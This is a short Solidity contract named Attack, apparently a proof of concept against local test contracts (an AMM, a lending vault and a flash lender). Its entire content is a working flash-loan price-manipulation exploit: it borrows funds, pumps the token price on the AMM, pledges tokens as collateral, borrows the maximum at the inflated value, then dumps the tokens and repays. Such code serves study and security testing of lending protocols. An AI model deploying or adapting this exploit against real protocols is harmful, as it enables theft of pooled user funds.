// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./SimpleAMM.sol"; import "./LendingVault.sol"; import "./FlashLender.sol";
contract Attack is IFlashBorrower {
    SimpleAMM amm; LendingVault vault; FlashLender lender; Token tkn; Token usdc;
    constructor(address a,address v,address l,address t,address u){
        amm=SimpleAMM(a);vault=LendingVault(v);lender=FlashLender(l);tkn=Token(t);usdc=Token(u);
    }
    function attack() external {lender.flashLoan(100_000e18);}
    function onFlashLoan(uint amt,uint fee) external {
        usdc.approve(address(amm),amt);
        uint got=amm.swapUsdcForToken(amt);        // 1. pump: 100 -> 399
        tkn.approve(address(vault),100e18);
        vault.deposit(100e18);                     // 2. pledge
        vault.borrow(vault.maxBorrow(address(this))); // 3. loan at an inflated cost
        tkn.approve(address(amm),got-100e18);
        amm.swapTokenForUsdc(got-100e18);          // 4. dump back
        usdc.approve(address(lender),amt+fee);     // 5. return
    }
}
